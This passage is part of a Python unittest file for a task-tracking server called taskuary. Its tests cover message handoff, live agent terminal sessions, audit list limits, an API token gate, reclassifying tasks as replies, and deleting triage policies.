            self.assertEqual(c.post(f'/api/tasks/{tid}/handoff', json={'channel': 'teams', 'text': 'x'}).status_code, 422)
        # ...and a send with no words is refused: it used to have the model write the forward and send it in one step, unseen
        with mock.patch.object(server.outbound, 'send_email') as send:
            no = c.post(f'/api/tasks/{tid}/handoff', json={'to': 'erin@northwind.example', 'text': '  '})
        self.assertEqual((no.status_code, send.called), (422, False))

    def test_a_live_session_is_visible_work(self):
        """A pty session is not a 'run', so the board used to show a task as Queued while its
        CLI sat there asking a question. Sessions now surface next to runs - with the idle
        time that separates 'thinking' from 'waiting on you'."""
        import time as _t
        from taskuary import terminal as term
        tid = c.post('/api/tasks', json={'Title': 'live one'}).json()['taskId']

        class FakeTerm:
            alive, task_id, agent, label = True, tid, 'coding', 'coding'
            sid, cwd, argv = 'sid1', 'C:/repo', ['claude']
            started = '2026-08-18 20:00:00'
            def __init__(self): self.last, self.file_reads = _t.time(), 0
            idle = term.Term.idle
            tail = lambda self, n=3: ['Christina needs an AD account created. How do you want it done?']
            def files(self): self.file_reads += 1; return ['taskuary/ad.py']
            info = term.Term.info

        term.SESSIONS['sid1'] = FakeTerm()
        try:
            t = next(x for x in c.get('/api/tasks').json()['data'] if x['TaskId'] == tid)
            self.assertEqual(t['Session']['agent'], 'coding')
            self.assertLess(t['Session']['idle'], 5)                       # just spoke = working
            self.assertEqual(term.SESSIONS['sid1'].file_reads, 0)          # task roster never shells out to git
            live = next(r for r in c.get('/api/runs/live').json()['data'] if r['TaskId'] == tid)
            self.assertEqual(term.SESSIONS['sid1'].file_reads, 1)          # rich Board read asks once
            self.assertEqual((live['kind'], live['RunId']), ('session', None))
            self.assertIn('How do you want it done?', live['tail'][0])
            self.assertEqual(c.get(f'/api/tasks/{tid}').json()['session']['sid'], 'sid1')
            self.assertEqual(term.SESSIONS['sid1'].file_reads, 1)          # selecting a task is lightweight too
            self.assertEqual(c.get('/api/terminals', params={'details': False}).status_code, 200)
            self.assertEqual(term.SESSIONS['sid1'].file_reads, 1)
            term.SESSIONS['sid1'].last -= 120                              # gone quiet: parked at its prompt
            t = next(x for x in c.get('/api/tasks').json()['data'] if x['TaskId'] == tid)
            self.assertGreater(t['Session']['idle'], term.IDLE_WAITING)
        finally:
            term.SESSIONS.pop('sid1', None)

    def test_runs_audit_ingest_status(self):
        self.assertEqual(c.get('/api/runs/999999').status_code, 404)
        self.assertIsInstance(c.get('/api/audit/recent').json()['data'], list)
        self.assertIn(c.get('/api/ingest/status').json()['status']['state'], ('idle', 'running'))
        self.assertEqual(c.post('/api/ingest/poll').json(), {'report': 'running'})
        self.assertNotIn('ingest_status', {s['Name'] for s in c.get('/api/settings').json()['data']})

    def test_list_limits_clamp_to_one_and_the_cap(self):
        # SQLite reads LIMIT -1 as "no limit": a negative limit used to hand back the whole table (#55)
        n = len(server.store.list_audit(limit=600))
        for i in range(max(0, 505 - n)): server.store.audit('task', 0, 'limit-probe', 'tester', detail={'i': i})
        for lim, want in ((-1, 1), (0, 1), (10000, 500)):
            self.assertEqual(len(c.get('/api/audit/recent', params={'limit': lim}).json()['data']), want)
        server.store.audit('setting', 0, 'limit-probe', 'assistant')
        self.assertEqual(len(c.get('/api/audit/assistant', params={'limit': -1}).json()['data']), 1)
        for u in ('/api/feed', '/api/handbook'): self.assertEqual(c.get(u, params={'limit': -1}).status_code, 200)

    def test_token_gate(self):
        # put it BACK, do not pop it: an install with no owner token is not a state that exists any
        # more (guard.ensure_tokens mints one), and popping it left every later test in the process
        # running against a door that was standing open
        was = server.cfg['server'].get('token')
        server.cfg['server']['token'] = 'secret'
        try:
            self.assertEqual(c.get('/api/settings').status_code, 401)
            self.assertEqual(c.get('/api/settings', headers={'X-Taskuary-Token': 'secret'}).status_code, 200)
            # Docker HEALTHCHECK has no header to send - the pulse stays open
            self.assertEqual(c.get('/api/health').status_code, 200)
            self.assertEqual(c.get('/api/health').json(), {'ok': True})
        finally:
            server.cfg['server']['token'] = was

    def test_health_is_open_without_a_token(self):
        self.assertEqual(c.get('/api/health').json(), {'ok': True})


    def test_reclassifying_to_reply_routes_the_task_into_review(self):
        """"This is not a coding task" - the mail asked for FILES, not a fix, and triage sent an
        agent at it. Switching the kind to reply is the correction: a reply is owed on the task, the
        way the question would have been handled at triage - its fact, never a card nobody wrote."""
        tid = c.post('/api/tasks', json={'Title': 'PTO true up', 'Kind': 'coding'}).json()['taskId']
        server.store.add_message({'TaskId': tid, 'ExternalId': 'graph:KIND1', 'Channel': 'email',
                                  'FromEmail': 'gw@corp.com', 'BodyText': 'can you send me the PTO files for July?',
                                  'Status': 'routed'})
        r = c.patch(f'/api/tasks/{tid}', json={'Kind': 'reply'})
        self.assertEqual(r.status_code, 200)
        self.assertEqual(c.get(f'/api/tasks/{tid}').json()['task']['Kind'], 'reply')
        pend = lambda: [x for x in c.get('/api/reviews', params={'status': 'pending'}).json()['data'] if x['TaskId'] == tid]
        self.assertEqual(pend(), []); self.assertTrue(server.store.task_has_tag(tid, 'reply-owed'))
        # saying it twice stacks nothing
        c.patch(f'/api/tasks/{tid}', json={'Kind': 'general'})
        c.patch(f'/api/tasks/{tid}', json={'Kind': 'reply'})
        self.assertEqual(pend(), []); self.assertTrue(server.store.task_has_tag(tid, 'reply-owed'))
        self.assertEqual(c.patch('/api/tasks/999999', json={'Kind': 'reply'}).status_code, 404)

    def test_reclassifying_a_machines_notice_to_reply_opens_no_reply_owed_and_says_why(self):
        # the stress round, 2026-11-10: a build service's notice reclassified as a question opened a reply owed to the notifier that no
        # door could ever fill - the same rule as arrival (ingest.owed_reply): a reply is owed only to somebody who reads one
        tid = c.post('/api/tasks', json={'Title': 'Build failed', 'Kind': 'coding'}).json()['taskId']
        server.store.add_message({'TaskId': tid, 'ExternalId': 'graph:KIND2', 'Channel': 'email', 'FromEmail': 'builds@ci.example',
                                  'BodyText': 'Build 4512 failed. Reply to re-run.', 'Status': 'routed', 'SenderClass': 'automated'})
        self.assertEqual(c.patch(f'/api/tasks/{tid}', json={'Kind': 'reply'}).status_code, 200)
        self.assertFalse([x for x in c.get('/api/reviews', params={'status': 'pending'}).json()['data'] if x['TaskId'] == tid])
        self.assertTrue([x for x in server.store.list_comments(tid) if 'nobody reads a reply' in x['Body']])



    def test_not_a_task_without_learning_deletes_and_teaches_nothing(self):
        """Someone answered 'yes' - that is chatter, not a verdict about the sender. The lighter
        not-a-task deletes the task and leaves no policy and no memory behind."""
        from taskuary import memory
        tid = c.post('/api/tasks', json={'Title': 'yes'}).json()['taskId']
        server.store.add_message({'TaskId': tid, 'ExternalId': 'graph:CHAT1', 'Channel': 'teams',
                                  'FromEmail': 'omar@vendor.example', 'BodyText': 'yes', 'Status': 'routed'})
        before_p, before_m = len(c.get('/api/policies').json()['data']), memory.rows(server.store, memory.INFERRED)
        r = c.post(f'/api/tasks/{tid}/not-a-task', json={'learn': False}).json()
        self.assertIsNone(r['learned'])
        self.assertEqual(len(c.get('/api/policies').json()['data']), before_p)
        self.assertEqual(memory.rows(server.store, memory.INFERRED), before_m)
        self.assertEqual(c.get(f'/api/tasks/{tid}').status_code, 404)   # the task is gone


if __name__ == '__main__':
    unittest.main()


class PolicyDeleteTests(unittest.TestCase):
    def test_delete_removes_the_rule_and_restores_a_skip_rules_history(self):
        from fastapi.testclient import TestClient
        from taskuary import server
        from taskuary.store import MemoryStore
        s = MemoryStore()
        with mock.patch.object(server, 'store', s):
            c = TestClient(server.app)
            mid = s.add_message({'ExternalId': 'z1', 'Channel': 'email', 'Subject': 'noise', 'FromEmail': 'flood@x.com', 'Status': 'filed'})
            pid = c.post('/api/policies', json={'Name': 'skip flood', 'Kind': 'sender', 'Pattern': 'flood@x.com',
                                                'Action': 'skip', 'Reason': 'flood'}).json()['policyId']
            self.assertEqual(s.get_message(mid)['Status'], 'skipped')                 # applied backwards
            self.assertEqual(c.delete(f'/api/policies/{pid}').json()['ok'], True)
            self.assertEqual([p for p in s.list_policies(active_only=False) if p['PolicyId'] == pid], [])
            self.assertNotEqual(s.get_message(mid)['Status'], 'skipped')              # history is back
            self.assertEqual(c.delete(f'/api/policies/{pid}').status_code, 404)
